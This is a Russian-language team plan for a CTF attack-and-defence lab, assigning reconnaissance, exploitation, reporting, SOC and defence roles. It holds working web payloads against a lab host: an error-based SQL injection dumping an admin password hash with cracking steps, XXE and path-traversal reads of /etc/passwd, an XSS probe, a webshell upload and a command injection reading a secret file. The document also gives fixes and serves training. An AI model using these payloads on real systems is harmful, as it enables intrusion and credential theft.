# Структура команд (CTF: vuln-lab)

## 0. Обзор


**Разделение на направления:**
- **RED** (атака на стенд соперника): команды 1, 2, 3.
- **BLUE** (оборона своего стенда): команды 4, 5.


```
teams-work/
├── recon/              # команда 1
│  
├── exploit/            # команда 2
│   
├── vuln-reports/       # команда 3
│  
├── soc/                # команда 4
│   
└── defense-reports/    # команда 5
    
```
---

## 1. Команда «Разведка» (RED)

**Цель:** составить карту атакуемой поверхности соперника и разметить приоритеты.

### Инструменты

| категория | инструменты |
|-----------|-------------|
| сеть/хосты | `nmap -sV -sC`, `nmap --script=http-enum`, `dig`, `whois`, `host` |
| HTTP-стек | `whatweb`, `wafw00f`, `curl -I`, `httpx -tech-detect -title -status-code` |
| перебор путей | `ffuf`, `gobuster dir`, `dirsearch` с SecLists (`raft-medium-directories.txt`, `api/api-endpoints.txt`) |
| краулинг | `katana`, `hakrawler` |
| пассивно | `gau`, `waybackurls`, Nikto, Burp Suite (proxy) |



### Критерии приоритета

- **HIGH:** принимает POST/PUT/DELETE; `admin/`, `manage/`; загрузка файлов; `login`/`auth`/`reset`/`token`; параметры типа `url=`, `redirect=`, `next=`; `/graphql`, `/swagger`, `/api/docs`.
- **MED:** числовой ID в пути + GET; экспорт/отчёты; пользовательский контент.
- **LOW:** статические страницы, публичные формы без параметров.


## Хосты
| host | ip | открытые порты | технологии | WAF |
|------|-----|---------------|-----------|-----|
| target.lab | 10.0.0.5 | 22, 80, 3306 | Apache 2.4, PHP 8.1, MySQL 8 | нет |

## Эндпойнты (приоритизированы)
| приоритет | url_template | методы | параметры | auth | заметка |
|-----------|--------------|--------|-----------|------|---------|
| HIGH | /admin/ping.php        | GET  | host            | admin     | принимает shell-meta, очевидный CMDi |
| HIGH | /admin/upload.php      | POST | file            | admin     | загрузка файлов — проверить расширения |
| HIGH | /moderator/search.php  | GET  | q               | moderator | error-based SQLi кандидат |
| MED  | /profile.php           | GET  | view            | user      | возможный path traversal |
| MED  | /import.php            | POST | xml body        | user      | XML-парсер — XXE? |
| LOW  | /register.php          | POST | username, pass  | нет       | стандартная регистрация |


---

## 2. Команда «Эксплуатация» (RED)

**Цель:** подтвердить или опровергнуть кандидатов из `recon.md` с воспроизводимым PoC.


### Инструменты

| класс уязвимости | инструменты |
|------------------|-------------|
| универсальные | `curl`, Burp Suite (Repeater/Intruder), свои скрипты на Python/Bash |
| SQLi | `sqlmap --technique=BT` (только boolean/time), ручной `extractvalue()` / `updatexml()` |
| XSS | `xsstrike`, ручной payload `<script>alert(document.domain)</script>` |
| Брутфорс паролей | `hydra`, `ffuf -w rockyou.txt` по POST-формам |
| Cracking хешей | `hashcat -m 0` (MD5), `john` (bcrypt — лотерея) |
| JWT | `jwt_tool` (alg:none, слабые секреты) |
| Command injection | `commix`, ручные `|`, `%0a`, `$()` |
| File upload | `curl -F` с альтернативными расширениями (`.phtml`, `.phar`, `.php5`) |
| XXE | ручной XML с `<!ENTITY ext SYSTEM "file:///etc/passwd">` |
| Path traversal / LFI | `curl` с payload `../../../../etc/passwd` |
| SSRF | `ssrfmap`, свой webhook (webhook.site) |
| Пакетные пробы | `nuclei` с community templates |



## VULN-001
- **class:** SQL Injection (Error-Based, extractvalue)
- **severity:** critical
- **url:** http://target.lab:8080/moderator/search.php
- **method:** GET
- **auth_required:** да (moderator / qwerty123, получен через брутфорс)

### PoC — запрос
```http
GET /moderator/search.php?q=a' AND extractvalue(1,concat(0x7e,substring((SELECT password_hash FROM users WHERE username='super_admin'),1,16)))-- - HTTP/1.1
Host: target.lab:8080
Cookie: PHPSESSID=<moderator-session>
```

### PoC — ответ (фрагмент)
```
HTTP/1.1 200 OK
...
XPATH syntax error: '~0571749e2ac330a7'
```

### Вывод
Первая половина MD5-хеша `super_admin`. Вторая — через `substring(...,17,16)`.
Полный хеш: `0571749e2ac330a7455809c6b0e7af90` = MD5("sunshine").


### ОПЦИОНАЛЬНО

### Impact
Полный дамп БД + админский пароль → вертикальная эскалация до `super_admin`.

### Шаги воспроизведения
1. Логин как `moderator`/`qwerty123`.
2. Отправить GET-запрос выше → увидеть `XPATH syntax error: '~...'` в теле ответа.
3. Повторить с `substring(...,17,16)` для второй половины.
4. Склеить 32 символа → `hashcat -m 0 hash.txt rockyou.txt` → пароль `sunshine`.

---

## 3. Команда «Отчёт по уязвимостям» (RED)

**Цель:** собрать финальный отчет. Никакой «новой информации» команда не добывает — только перекладывает и переводит на человеческий язык.



## VULN-001: SQL Injection в /moderator/search.php

- **Серьёзность:** Critical
- **URL:** http://target.lab:8080/moderator/search.php
- **Метод/параметр:** GET / q
- **Нужна авторизация:** moderator

### Описание
Параметр `q` в поиске модератора подставляется в SQL-запрос без параметризации. Ошибки MySQL отдаются в ответ — это даёт возможность атаки типа error-based через `extractvalue()` и выгрузки произвольных данных БД. + PoC, если написали.

### Impact
Атакующий получает пароль администратора и любые данные БД → полный захват приложения.

### Как починить
1. Перевести запрос на prepared statements (`PDO::prepare(...)`).
2. Скрыть mysql-ошибки от пользователя.
3. Ограничить права DB-пользователя модератора на чтение `users.password_hash`.

По желанию CVSS — добавить отдельной строкой `**CVSS:** 9.8 (AV:N/AC:L/...)`.

---

## 4. Команда «SOC» (BLUE)

**Цель:** в реальном времени наблюдать наш стенд, отмечать инциденты, отдавать краткую ленту команде 5.


Короткая лента «одна строка = одно событие» + сводка в конце дня.

```
SOC timeline — 2026-04-18

[14:02:11] [xss_probe]         10.0.0.99  GET /search?q=<script>alert(1)</script>     — low, одиночный пробник
[14:23:05] [sqli_error_based]  10.0.0.99  GET /moderator/search.php?q=a' AND extractvalue(...)  — CRITICAL, 12 запросов за минуту
[14:23:40] [bruteforce]        10.0.0.99  15 fail / 60s на /login.php (user=moderator)
[14:45:18] [webshell_upload]   10.0.0.99  POST /admin/upload.php → shell.phtml
[14:45:59] [command_injection] 10.0.0.99  GET /admin/ping.php?host=127.0.0.1|cat%20/home/super_admin/super-secret.txt
```

Правило для SOC: **не интерпретировать**, не писать «как чинить» — это работа команды 5. SOC просто фиксирует, что видно в логах.

---

## 5. Команда «Отчёт защиты» (BLUE)

**Цель:** для каждого инцидента из SOC timeline объяснить что/почему/как чинить.


## INC-001 — SQLi на /moderator/search.php

- **Когда:** 2026-04-18 14:23:05 – 14:24:10 (12 запросов за ~1 мин)
- **Источник:** 10.0.0.99
- **Класс атаки:** Error-Based SQL Injection (extractvalue).

### Что произошло
Атакующий, уже авторизованный как `moderator`, через параметр `q` на `/moderator/search.php` извлёк MD5-хеш пароля `super_admin` — двумя запросами (по 16 символов из-за 32-символьного лимита XPATH-ошибки).


### Как чинить
1. Prepared statement: `PDO::prepare('SELECT ... WHERE title LIKE ?')`.
2. Перехват ошибок mysql, пользователю — общая страница 500.
3. На уровне БД ограничить `moderator_db_user` доступ к `users.password_hash`.

---